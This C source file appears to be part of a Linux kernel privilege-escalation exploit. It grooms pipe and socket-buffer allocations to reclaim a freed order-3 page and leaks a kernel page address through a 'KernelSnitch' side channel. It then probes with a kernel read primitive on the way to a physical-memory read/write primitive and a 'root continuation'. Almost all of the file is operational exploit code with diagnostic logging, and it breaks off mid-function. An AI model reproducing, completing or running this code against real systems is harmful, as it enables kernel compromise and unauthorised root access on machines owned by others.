#include "common.h"

#if defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE
#include P0_FINGERPRINT_HEADER
#endif

#define PIPE_SHAPE_ROUNDS 0
#define PHYSRW_PROOF_OFF (ORDER3_SIZE - (ORDER3_SIZE % MM_STRUCT_SZ))
#define PHYSRW_PROOF64_DELTA 0x40
#define PHYS_READ_TAG "nebusec_70687973727730"
#define PHYS_WRITE_TAG "nebusec_70687973727731"
#define PHYS64_SEED 0x306365737562656eULL
#define PHYS64_NEXT 0x316365737562656eULL
#define PIPE_ORDER3_PROBE_MAX 512
#define PIPE_ORDER3_STREAM_LEN (ORDER3_SIZE - SKB_DATA_DELTA)
#define PIPE_ORDER3_MAGIC 0x335245444c4f4847ULL

static int pipe_objects_ready;
static int pipe_fds_n[PIPE_N_COUNT][2];
static int pipe_fds_c[PIPE_C_COUNT][2];
static int pipe_fds_e[PIPE_E_COUNT][2];
static int pipe_fds_drain[PIPE_DRAIN][2];
static int pipe_fds_reclaim[PIPE_RECLAIM][2];
#if defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE
static int p0_gate_holders[PIPE_RECLAIM][2];
static int p0_gate_holders_initialized;
#endif

static size_t pipe_read_result(int fd, void *data, size_t size,
                               int *error_out) {
  size_t total = 0;
  *error_out = 0;
  while (total < size) {
    ssize_t got = read(fd, (char *)data + total, size - total);
    if (got > 0) {
      total += (size_t)got;
      continue;
    }
    if (got == 0)
      break;
    if (errno == EINTR)
      continue;
    *error_out = errno;
    break;
  }
  return total;
}

pid_t pipe_prepare_child = -1;
uint64_t kmalloc_pipe_cache;
uint64_t kmalloc_normal_1k_cache;
uint64_t kmalloc_normal_2k_cache;
uint64_t kmalloc_cgroup_1k_cache;
uint64_t kmalloc_cgroup_2k_cache;
uint64_t candidate_slab_cache;
int pipe_cache_gate_ok;
int pipe_cache_page_index = -1;
int pipe_cache_slot_hit = -1;
uint64_t pipe_page_slab_cache[PIPE_CANDIDATE_PAGES];
uint32_t pipe_page_type[PIPE_CANDIDATE_PAGES];
uintptr_t pipebuf_page_base;
uintptr_t pipebuf_addr;
int pipebuf_pipe_idx = -1;
char physrw_readback[64];
char physrw_after_write[64];
int physrw_read_ok;
int physrw_write_ok;
int physrw_restore_attempted;
int physrw_restore_ok;
int pipe_scan_vmemmap;
int pipe_scan_ops;
int pipe_scan_len;
int pipe_probe_found;
uint64_t pipe_probe_page;
uint64_t pipe_probe_ops;
uint64_t pipe_probe_private;
uint32_t pipe_probe_len;
uint32_t pipe_probe_flags;
uint64_t pipe_scan_first_page;
uint64_t pipe_scan_first_ops;
uint64_t pipe_scan_q0;
uint64_t pipe_scan_q1;
uint64_t pipe_scan_q2;
uint64_t pipe_scan_q3;
uint32_t pipe_scan_first_len;
uint32_t pipe_scan_first_flags;
uint64_t physrw_read64_before;
uint64_t physrw_read64_after;
uint64_t physrw_write64_value;
int physrw_read64_ok;
int physrw_write64_ok;

void init_ctx(struct mm_ctx *ctx, size_t cnt) {
  ctx->mm_cnt = cnt;
  ctx->childs = calloc(sizeof(pid_t), cnt);
  ctx->memfds = calloc(sizeof(int), cnt);
}

void resize_pipe_slots(int pipefd[2], size_t slots) {
  SYSCHK(fcntl(pipefd[0], F_SETPIPE_SZ, slots * PAGE_SIZE));
}

void make_pipe_object(int pipefd[2]) {
  SYSCHK(pipe(pipefd));
  resize_pipe_slots(pipefd, 2);
}

void alloc_pipe_object(int pipefd[2]) {
  resize_pipe_slots(pipefd, PIPE_BUFFER_SLOTS);
}

void free_pipe_object(int pipefd[2]) {
  resize_pipe_slots(pipefd, 2);
}

void shape_pipe_cache_once(void) {
  for (size_t i = 0; i < PIPE_N_COUNT; i++) {
    alloc_pipe_object(pipe_fds_n[i]);
  }
  for (size_t i = 0; i < PIPE_C_COUNT; i++) {
    alloc_pipe_object(pipe_fds_c[i]);
  }
  for (size_t i = 0; i < PIPE_E_COUNT; i++) {
    alloc_pipe_object(pipe_fds_e[i]);
  }
  for (size_t i = 0; i < PIPE_N_COUNT; i += PIPE_OBJS_PER_SLAB) {
    free_pipe_object(pipe_fds_n[i]);
  }
  for (size_t i = 0; i < PIPE_E_COUNT; i++) {
    free_pipe_object(pipe_fds_e[i]);
  }
  for (size_t i = 0; i < PIPE_C_COUNT; i += PIPE_OBJS_PER_SLAB) {
    free_pipe_object(pipe_fds_c[i]);
  }
}

void shape_pipe_cache(void) {
  for (int round = 0; round < PIPE_SHAPE_ROUNDS; round++) {
    for (size_t i = 0; i < PIPE_N_COUNT; i++) {
      free_pipe_object(pipe_fds_n[i]);
    }
    for (size_t i = 0; i < PIPE_C_COUNT; i++) {
      free_pipe_object(pipe_fds_c[i]);
    }
    for (size_t i = 0; i < PIPE_E_COUNT; i++) {
      free_pipe_object(pipe_fds_e[i]);
    }
    shape_pipe_cache_once();
  }
}

struct pipe_order3_probe {
  int sv[2];
  uint64_t magic;
};

struct pipe_order3_state {
  struct pipe_order3_probe *probes;
  unsigned char *payload;
};

static void pipe_reclaim_snapshot(
    const char *phase, uintptr_t base, size_t allocations);

static struct pipe_order3_state *pipe_prepare_order3_probes(void) {
  struct pipe_order3_state *state = calloc(1, sizeof(*state));
  if (!state)
    return NULL;
  state->probes = calloc(PIPE_ORDER3_PROBE_MAX + 1,
                         sizeof(*state->probes));
  state->payload = malloc(PIPE_ORDER3_STREAM_LEN);
  if (!state->probes || !state->payload) {
    free(state->payload);
    free(state->probes);
    free(state);
    return NULL;
  }

  for (size_t i = 0; i <= PIPE_ORDER3_PROBE_MAX; i++) {
    state->probes[i].sv[0] = -1;
    state->probes[i].sv[1] = -1;
    if (socketpair(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0,
                   state->probes[i].sv) != 0) {
      pr_warning("pipe order-3 socket precreate stopped at %zu errno=%d\n",
                 i, errno);
      break;
    }
  }
  return state;
}

static int pipe_probe_sample(uintptr_t base, uint64_t magic, int probe,
                             int *read_failures) {
#if defined(RMG_DIAG_PIPE_ORACLE) && RMG_DIAG_PIPE_ORACLE
  uint64_t first[8] = {0};
  uint64_t last[8] = {0};
  errno = 0;
  ssize_t first_ret = kernel_read_data(-1, base, first, sizeof(first));
  int first_errno = errno;
  errno = 0;
  ssize_t last_ret = kernel_read_data(
      -1, base + ORDER3_SIZE - sizeof(last), last, sizeof(last));
  int last_errno = errno;
  int first_matches = 0;
  int last_matches = 0;
  if (first_ret != (ssize_t)sizeof(first))
    (*read_failures)++;
  if (last_ret != (ssize_t)sizeof(last))
    (*read_failures)++;
  for (size_t i = 0; i < sizeof(first) / sizeof(first[0]); i++) {
    first_matches += first[i] == magic;
    last_matches += last[i] == magic;
  }
  if (probe < 3 || (probe + 1) % 64 == 0 ||
      probe == PIPE_ORDER3_PROBE_MAX - 1) {
    pr_info("pipe order-3 sample probe=%d magic=%016llx "
            "read_first=%zd/%d read_last=%zd/%d "
            "first=%016llx,%016llx last=%016llx,%016llx "
            "matches=%d/8,%d/8\n",
            probe, (unsigned long long)magic,
            first_ret, first_errno, last_ret, last_errno,
            (unsigned long long)first[0],
            (unsigned long long)first[7],
            (unsigned long long)last[0],
            (unsigned long long)last[7], first_matches, last_matches);
  }
  return first_ret == (ssize_t)sizeof(first) &&
         last_ret == (ssize_t)sizeof(last) &&
         first_matches == 8 && last_matches == 8;
#else
  (void)probe;
  (void)read_failures;
  uint64_t first[8] = {0};
  uint64_t last[8] = {0};
  if (kernel_read_data(-1, base, first, sizeof(first)) !=
          (ssize_t)sizeof(first) ||
      kernel_read_data(-1, base + ORDER3_SIZE - sizeof(last),
                       last, sizeof(last)) != (ssize_t)sizeof(last))
    return 0;
  for (size_t i = 0; i < sizeof(first) / sizeof(first[0]); i++) {
    if (first[i] != magic || last[i] != magic)
      return 0;
  }
  return 1;
#endif
}

static int pipe_alloc_order3_probe(struct pipe_order3_state *state,
                                   int index, uint64_t magic) {
  struct pipe_order3_probe *probe = &state->probes[index];
  if (probe->sv[0] < 0 || probe->sv[1] < 0)
    return 0;
  probe->magic = magic;
  for (size_t off = 0; off + sizeof(magic) <= PIPE_ORDER3_STREAM_LEN;
       off += sizeof(magic))
    memcpy(state->payload + off, &magic, sizeof(magic));
  ssize_t sent = send(probe->sv[0], state->payload,
                      PIPE_ORDER3_STREAM_LEN, 0);
  return sent == PIPE_ORDER3_STREAM_LEN;
}

static int pipe_drain_order3_probe(struct pipe_order3_state *state,
                                   int index) {
  struct pipe_order3_probe *probe = &state->probes[index];
  size_t drained = 0;
  while (drained < PIPE_ORDER3_STREAM_LEN) {
    ssize_t got = recv(probe->sv[1], state->payload + drained,
                       PIPE_ORDER3_STREAM_LEN - drained, 0);
    if (got < 0 && errno == EINTR)
      continue;
    if (got <= 0)
      break;
    drained += (size_t)got;
  }
  return drained == PIPE_ORDER3_STREAM_LEN;
}

/* Drain order-3 buddy lists with one-fragment AF_UNIX stream skbs while the
 * configfs read primitive watches the exact released page. Socket objects are
 * created before release so only the skb head and one order-3 page are
 * allocated inside the critical window. Once a unique marker covers both
 * ends of the page, keep adjacent allocations alive, free only the capturing
 * skb, and let the next kmalloc-1k slab take the unmerged order-3 block. */
static int pipe_stage_exact_order3(uintptr_t base,
                                   struct pipe_order3_state *state) {
  int captured = -1;
  int allocated = 0;
  int read_failures = 0;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("oracle-loop-start", base, PIPE_ORDER3_PROBE_MAX);
#endif
  for (int i = 0; i < PIPE_ORDER3_PROBE_MAX; i++) {
    uint64_t magic = PIPE_ORDER3_MAGIC ^ (uint64_t)(i + 1);
    if (!pipe_alloc_order3_probe(state, i, magic))
      break;
    allocated++;
    int matched = pipe_probe_sample(base, magic, i, &read_failures);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    if (i < 4 || (i + 1) % 64 == 0)
      rmg_diag_checkpoint(matched ? "oracle-hit" : "oracle-probe",
                          i + 1, read_failures);
#endif
    if (matched) {
      captured = i;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("oracle-captured", i, read_failures);
#endif
      break;
    }
  }
  if (captured < 0) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("oracle-miss", allocated, read_failures);
#endif
#if defined(RMG_DIAG_PIPE_ORACLE) && RMG_DIAG_PIPE_ORACLE
    pr_warning("pipe order-3 oracle missed target after %d probes "
               "read_failures=%d\n", allocated, read_failures);
    pipe_reclaim_snapshot("oracle-miss", base, allocated);
#else
    pr_warning("pipe order-3 oracle missed target after %d probes\n",
               allocated);
#endif
    return 0;
  }

  /* One allocation after the hit holds the split buddy when the captured
   * target was the lower half. The previous allocation already holds it when
   * the target was the upper half. It also keeps the target skb's kmalloc-4k
   * head slab non-empty when that skb is freed. */
  int guard = captured + 1;
  if (guard <= PIPE_ORDER3_PROBE_MAX) {
    uint64_t magic = PIPE_ORDER3_MAGIC ^ (uint64_t)(guard + 1);
    if (pipe_alloc_order3_probe(state, guard, magic))
      allocated++;
  }

  /* Keep the drain arrays allocated while releasing the marked skb and
   * growing the reclaim population. This matches the successful standalone
   * reference ordering: the target order-3 page is freed while existing
   * kmalloc-1k slabs remain occupied, so reclaim growth can consume it. */
  int drained = pipe_drain_order3_probe(state, captured);
  close(state->probes[captured].sv[0]);
  close(state->probes[captured].sv[1]);
  state->probes[captured].sv[0] = -1;
  state->probes[captured].sv[1] = -1;
  pr_info("pipe order-3 oracle captured probe=%d allocated=%d guard=%d "
          "drain_arrays=%d drained=%d\n",
          captured, allocated,
          state->probes[guard].sv[0] >= 0 ? guard : -1,
          PIPE_DRAIN, drained);
  pipe_reclaim_snapshot(drained ? "skb-freed" : "skb-drain-incomplete",
                        base, 0);
  return drained;
}

static uintptr_t prepare_controlled_pipe_buffer_page_child(void) {
  int target_fds[ORDER3_SIZE / MM_STRUCT_SZ];
  uintptr_t base = 0;
  uintptr_t buddy_base = 0;
  int buddy_guard_fd = -1;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("mmcollect-child-start", 0, 0);
#endif
  if (!collect_controlled_mm_slab_page(
          &base, target_fds, &buddy_guard_fd, &buddy_base)) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("mmcollect-child-failed", 0, 0);
#endif
    pr_error("controlled pipe mm group collection failed\n");
    return 0;
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("mmcollect-child-done", base, buddy_base);
  rmg_diag_checkpoint("pipe-probes-start", base, buddy_guard_fd);
#endif
  pr_info("controlled pipe optional guard fd=%d buddy=%016zx\n",
          buddy_guard_fd, buddy_base);

  struct pipe_order3_state *order3_state = pipe_prepare_order3_probes();
  if (!order3_state) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("pipe-precreate-failed", 0, 0);
#endif
    pr_warning("pipe order-3 probe precreate failed\n");
    return 0;
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pipe-probes-done", base, 0);
  rmg_diag_checkpoint("pipe-drain-precreate-start", base, PIPE_DRAIN);
#endif

  /* Fill the kmalloc-1k cache with the drain population first. The exact
   * target stays pinned by its probe while those arrays are shrunk; draining
   * the probe then releases the target after the old slabs. */
#if RMG_DIAG_PIPE_DRAIN_TRACE
  size_t drain_resize_failures = 0;
#endif
  for (size_t i = 0; i < PIPE_DRAIN; i++) {
#if RMG_DIAG_PIPE_DRAIN_TRACE
    const int requested_size = PIPE_BUFFER_SLOTS * PAGE_SIZE;
    errno = 0;
    int resize_result = fcntl(pipe_fds_drain[i][0], F_SETPIPE_SZ,
                              requested_size);
    int resize_errno = resize_result == -1 ? errno : 0;
    if (resize_result == -1) {
      drain_resize_failures++;
      rmg_diag_checkpoint("pipe-drain-resize-failed", i, resize_errno);
      pr_error("pipe drain F_SETPIPE_SZ failed index=%zu requested=%d "
               "errno=%d\n", i, requested_size, resize_errno);
    }
    if ((i + 1) % 16 == 0 || i + 1 == PIPE_DRAIN) {
      rmg_diag_checkpoint("pipe-drain-resize-progress", i + 1,
                          resize_result);
    }
#else
    alloc_pipe_object(pipe_fds_drain[i]);
#endif
  }
#if RMG_DIAG_PIPE_DRAIN_TRACE
  if (drain_resize_failures) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("pipe-drain-resize-abort", drain_resize_failures,
                        PIPE_DRAIN);
#endif
    pr_error("pipe drain incomplete: %zu/%d F_SETPIPE_SZ operations failed; "
             "aborting before slab release and root continuation\n",
             drain_resize_failures, PIPE_DRAIN);
    return 0;
  }
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pipe-drain-precreate-done", base, PIPE_DRAIN);
#endif

  int anchor_fd = -1;
  unsigned long slabs_before = 0;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("mm-release-start", base, PIPE_DRAIN);
#endif
  if (!release_controlled_mm_slab_page(
          target_fds, &anchor_fd, &slabs_before)) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("mm-release-failed", base, 0);
#endif
    return 0;
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("mm-release-done", anchor_fd, slabs_before);
#endif

  if (!pipe_stage_exact_order3(base, order3_state)) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("oracle-stage-failed", base, 0);
#endif
    return 0;
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("oracle-stage-done", base, 0);
  rmg_diag_checkpoint("pipe-reclaim-start", base, PIPE_RECLAIM);
#endif

  size_t reclaim_allocations = 0;
#if RMG_DIAG_PIPE_CACHE_RECHECK
  size_t first_cache_match = 0;
  const size_t cache_recheck_interval =
      PIPE_OBJS_PER_SLAB * RMG_DIAG_PIPE_CACHE_RECHECK_INTERVAL_SLABS;
  const size_t cache_recheck_min =
      PIPE_OBJS_PER_SLAB * RMG_DIAG_PIPE_CACHE_RECHECK_MIN_SLABS;
  const size_t reclaim_cycle_limit = RMG_DIAG_PIPE_CACHE_RECHECK_CYCLES;
#else
  const size_t reclaim_cycle_limit = 1;
#endif
  size_t reclaim_cycle_used = 0;
  for (size_t cycle = 1; cycle <= reclaim_cycle_limit; cycle++) {
    reclaim_cycle_used = cycle;
#if RMG_DIAG_PIPE_CACHE_RECHECK
    int cache_match_at_cycle_cap = 0;
#endif
  for (size_t i = 0; i < PIPE_RECLAIM; i++) {
    alloc_pipe_object(pipe_fds_reclaim[i]);
    size_t allocations = i + 1;
    reclaim_allocations = allocations;
#if RMG_DIAG_PIPE_CACHE_RECHECK
    if (allocations % cache_recheck_interval == 0 ||
        allocations == PIPE_RECLAIM) {
      pipebuf_page_base = base;
      int batch_cache_match = pipe_reclaim_cache_gate(-1);
      uintptr_t batch_cache_page = pipebuf_page_base;
      pipebuf_page_base = base;
      pr_info("pipe reclaim cache recheck cycle=%zu allocations=%zu "
              "result=%d page_index=%d page=%016zx cache=%016llx\n",
              cycle, allocations, batch_cache_match, pipe_cache_page_index,
              batch_cache_page,
              (unsigned long long)candidate_slab_cache);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint(batch_cache_match ? "pipe-cache-recheck-match" :
                                               "pipe-cache-recheck-miss",
                          allocations,
                          batch_cache_match ? pipe_cache_page_index : -1);
#endif
      if (batch_cache_match) {
        if (!first_cache_match)
          first_cache_match = allocations;
        if (allocations >= cache_recheck_min) {
          cache_match_at_cycle_cap = 1;
          pr_info("pipe reclaim cache gate passed cycle=%zu "
                  "allocations=%zu first_match=%zu cap=%d\n",
                  cycle, allocations, first_cache_match, PIPE_RECLAIM);
          break;
        }
      }
    }
#endif
    int trace_batch = 0;
#if RMG_DIAG_PIPE_RECLAIM_TRACE
    trace_batch = allocations % PIPE_OBJS_PER_SLAB == 0;
#endif
    if (allocations == PIPE_DRAIN || allocations == PIPE_DRAIN + 1 ||
        allocations == PIPE_RECLAIM
#if defined(RMG_DIAG_PIPE_GROWTH) && RMG_DIAG_PIPE_GROWTH
        || allocations == 128 || allocations == 256 || allocations == 384 ||
        allocations == 512 || allocations == 640
#endif
        || trace_batch) {
      pipe_reclaim_snapshot("pipe-growth", base, allocations);
    }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    if (allocations % 128 == 0 || allocations == PIPE_RECLAIM)
      rmg_diag_checkpoint("pipe-reclaim-progress", allocations, base);
#endif
  }
#if RMG_DIAG_PIPE_CACHE_RECHECK
    if (cache_match_at_cycle_cap || cycle == reclaim_cycle_limit)
      break;
    pr_info("pipe reclaim cache miss after cycle=%zu; shrinking the "
            "same %d-pipe pool before bounded retry\n",
            cycle, PIPE_RECLAIM);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("pipe-reclaim-cycle-shrink-start", cycle,
                        PIPE_RECLAIM);
#endif
    for (size_t i = 0; i < PIPE_RECLAIM; i++)
      free_pipe_object(pipe_fds_reclaim[i]);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("pipe-reclaim-cycle-shrink-done", cycle,
                        PIPE_RECLAIM);
#endif
#else
    break;
#endif
  }

  unsigned long slabs_after = controlled_mm_slab_count();
  pr_info("controlled pipe reclaim base=%016zx drain=%d reclaim=%zu/%d "
          "cycles=%zu/%zu anchor=%d slabs=%lu->%lu\n",
          base, PIPE_DRAIN, reclaim_allocations, PIPE_RECLAIM,
          reclaim_cycle_used, reclaim_cycle_limit, anchor_fd, slabs_before,
          slabs_after);
  if (!slabs_after || slabs_after >= slabs_before) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("mm-slab-gate-reject", slabs_before, slabs_after);
#endif
    pr_warning("controlled pipe reclaim rejected: mm slab not discarded\n");
    return 0;
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("mm-slab-gate-pass", slabs_before, slabs_after);
#endif

  /* A lower global mm-slab count does not prove that this exact order-3
   * allocation was reused by the pipe-object cache. Verify its page metadata
   * before handing the candidate back to the caller. The cache gate may set
   * pipebuf_page_base to the matching 4 KiB subpage; preserve the original
   * order-3 base for the later pipe_buffer scan. */
  uintptr_t order3_base = base;
  pipebuf_page_base = order3_base;
  int cache_reclaimed = pipe_reclaim_cache_gate(-1);
  uintptr_t cache_page = pipebuf_page_base;
  pipebuf_page_base = order3_base;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint(cache_reclaimed ? "pipe-cache-gate-match" :
                                           "pipe-cache-gate-miss",
                      (unsigned long long)pipe_cache_page_index,
                      (unsigned long long)cache_page);
#endif
  if (!cache_reclaimed ||
      (cache_page & ~(ORDER3_SIZE - 1)) != order3_base) {
    pr_warning("controlled pipe reclaim rejected: target page is not in "
               "the expected pipe cache cache_match=%d page_index=%d "
               "matched_page=%016zx order3_base=%016zx\n",
               cache_reclaimed, pipe_cache_page_index,
               cache_page, order3_base);
    return 0;
  }
  pr_info("controlled pipe reclaim verified target page=%016zx "
          "page_index=%d cache=%016llx\n",
          cache_page, pipe_cache_page_index,
          (unsigned long long)candidate_slab_cache);
  return base;
}

uintptr_t prepare_pipe_buffer_page_child(void) {
  if (getenv("CONTROLLED_RECLAIM"))
    return prepare_controlled_pipe_buffer_page_child();
  struct mm_ctx prep;
  struct mm_ctx spray;
  struct mm_ctx pre;
  struct mm_ctx post;
  size_t objs_per_slab = ORDER3_SIZE / MM_STRUCT_SZ;

  init_ctx(&prep, 32 * objs_per_slab);
  init_ctx(&spray, (1 + MM_PARTIALS) * objs_per_slab);
  init_ctx(&pre, objs_per_slab - 1);
  init_ctx(&post, objs_per_slab);

  for (size_t i = 0; i < prep.mm_cnt; i++) {
    prep.childs[i] = -1;
    prep.memfds[i] = clone_memfd();
  }
  for (size_t i = 0; i < spray.mm_cnt; i++) {
    spray.childs[i] = -1;
    spray.memfds[i] = clone_memfd();
  }

  setup_kernelsnitch();

  for (size_t i = 0; i < pre.mm_cnt; i++) {
    pre.childs[i] = -1;
    pre.memfds[i] = clone_memfd();
  }
  pid_t leak_child = clone_leak_child();
  for (size_t i = 0; i < post.mm_cnt; i++) {
    post.childs[i] = -1;
    post.memfds[i] = clone_memfd();
  }
  int leak_memfd = open_memfd(leak_child);

  for (size_t i = 0; i < pre.mm_cnt; i++) {
    kill_child(pre.childs[i]);
  }
  for (size_t i = 0; i < post.mm_cnt; i++) {
    kill_child(post.childs[i]);
  }
  for (size_t i = 0; i < spray.mm_cnt; i++) {
    kill_child(spray.childs[i]);
  }
  SYSCHK(waitpid(leak_child, NULL, 0));

  if (!kernelsnitch_collisions_ready()) {
    pr_error("pipe KernelSnitch collision finding failed\n");
  }

  unsigned char *buf = malloc(SKB_SEND_SIZE);
  memset(buf, 0x50, SKB_SEND_SIZE);

  int skb_sv[2];
  int pcp_sv[2];
  SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, skb_sv));
  SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, pcp_sv));

  struct iovec iov;
  memset(&iov, 0, sizeof(iov));
  iov.iov_base = buf;
  iov.iov_len = SKB_SEND_SIZE;

  struct msghdr msg;
  memset(&msg, 0, sizeof(msg));
  msg.msg_iov = &iov;
  msg.msg_iovlen = 1;

  SYSCHK(sendmsg(pcp_sv[0], &msg, 0));
  pin_to_core(CORE);

  sched_yield();
  sched_yield();
  sched_yield();
  sched_yield();
  for (size_t i = 0; i < pre.mm_cnt; i++) {
    SYSCHK(close(pre.memfds[i]));
    pre.memfds[i] = -1;
  }
  for (size_t i = 0; i < post.mm_cnt - 1; i++) {
    SYSCHK(close(post.memfds[i]));
    post.memfds[i] = -1;
  }
  for (size_t i = 0; i < spray.mm_cnt; i += objs_per_slab) {
    SYSCHK(close(spray.memfds[i]));
    spray.memfds[i] = -1;
  }
  SYSCHK(close(pcp_sv[0]));
  SYSCHK(close(pcp_sv[1]));

  sched_yield();
  sched_yield();
  sched_yield();
  sched_yield();
  SYSCHK(close(leak_memfd));
  SYSCHK(sendmsg(skb_sv[0], &msg, 0));

  run_kernelsnitch_bruteforce();
  uintptr_t leaked = cleanup_kernelsnitch();
  if (leaked == (uintptr_t)-1) {
    pr_error("pipe KernelSnitch sk_buff page leak failed\n");
  }
  uintptr_t base = leaked & ~(ORDER3_SIZE - 1);

  shape_pipe_cache();

  for (size_t i = 0; i < PIPE_DRAIN; i++) {
    alloc_pipe_object(pipe_fds_drain[i]);
  }

  pin_to_core(CORE);
  SYSCHK(close(skb_sv[0]));
  SYSCHK(close(skb_sv[1]));
  for (size_t i = 0; i < PIPE_RECLAIM; i++) {
    alloc_pipe_object(pipe_fds_reclaim[i]);
  }

  close_ctx_memfds(&prep);
  close_ctx_memfds(&spray);
  close_ctx_memfds(&pre);
  close_ctx_memfds(&post);
  free_ctx_storage(&prep);
  free_ctx_storage(&spray);
  free_ctx_storage(&pre);
  free_ctx_storage(&post);
  free(buf);
  return base;
}

uintptr_t prepare_pipe_buffer_page(void) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pipe-page-prepare-start", 0, 0);
#endif
  if (PIPE_SHAPE_ROUNDS != 0) {
    for (size_t i = 0; i < PIPE_N_COUNT; i++) {
      make_pipe_object(pipe_fds_n[i]);
    }
    for (size_t i = 0; i < PIPE_C_COUNT; i++) {
      make_pipe_object(pipe_fds_c[i]);
    }
    for (size_t i = 0; i < PIPE_E_COUNT; i++) {
      make_pipe_object(pipe_fds_e[i]);
    }
  }
  for (size_t i = 0; i < PIPE_DRAIN; i++) {
    make_pipe_object(pipe_fds_drain[i]);
  }
  for (size_t i = 0; i < PIPE_RECLAIM; i++) {
    make_pipe_object(pipe_fds_reclaim[i]);
  }
  pipe_objects_ready = 1;

  int result_pipe[2];
  SYSCHK(pipe(result_pipe));
  pid_t child = SYSCHK(fork());
  if (child == 0) {
    SYSCHK(prctl(PR_SET_PDEATHSIG, SIGKILL));
    if (getppid() == 1) {
      _exit(1);
    }
    SYSCHK(close(result_pipe[0]));
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("pipe-page-child-start", getpid(),
                        getenv("CONTROLLED_RECLAIM") != NULL);
#endif
    uintptr_t base = prepare_pipe_buffer_page_child();
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("pipe-page-child-pre-handoff", base, getpid());
#endif
    pr_info("pipe page child result pid=%d base=%016zx\n", getpid(), base);
    for (size_t i = 0; i < PIPE_DRAIN; i++) {
      close(pipe_fds_drain[i][0]);
      close(pipe_fds_drain[i][1]);
      pipe_fds_drain[i][0] = -1;
      pipe_fds_drain[i][1] = -1;
    }
    ssize_t sent = write(result_pipe[1], &base, sizeof(base));
    int write_errno = errno;
    pr_info("pipe page child handoff pid=%d write=%zd expected=%zu errno=%d\n",
            getpid(), sent, sizeof(base), sent < 0 ? write_errno : 0);
    if (sent != (ssize_t)sizeof(base))
      _exit(2);
    for (;;) {
      sleep(60);
    }
  }

  pipe_prepare_child = child;
  SYSCHK(close(result_pipe[1]));
  uintptr_t base = 0;
  int read_errno = 0;
  size_t got = pipe_read_result(
      result_pipe[0], &base, sizeof(base), &read_errno);
  SYSCHK(close(result_pipe[0]));
  if (got != sizeof(base)) {
    int status = 0;
    pid_t waited = waitpid(child, &status, WNOHANG);
    pr_error("pipe page child handoff incomplete pid=%d got=%zu expected=%zu "
             "errno=%d wait=%d status=%d\n",
             child, got, sizeof(base), read_errno, waited, status);
    if (waited == 0) {
      kill(child, SIGKILL);
      while (waitpid(child, &status, 0) < 0 && errno == EINTR) {}
      pr_warning("pipe page child stopped after incomplete handoff pid=%d "
                 "status=%d\n", child, status);
    }
    pipe_prepare_child = -1;
    return 0;
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pipe-page-parent-handoff", base, child);
#endif
  if (!base) {
    pr_error("pipe page child reported a null base pid=%d\n", child);
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pipe-parent-drain-close-start", PIPE_DRAIN, child);
#endif
  for (size_t i = 0; i < PIPE_DRAIN; i++) {
    close(pipe_fds_drain[i][0]);
    close(pipe_fds_drain[i][1]);
    pipe_fds_drain[i][0] = -1;
    pipe_fds_drain[i][1] = -1;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    if ((i + 1) % 16 == 0 || i + 1 == PIPE_DRAIN) {
      rmg_diag_checkpoint("pipe-parent-drain-close-progress", i + 1,
                          child);
    }
#endif
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
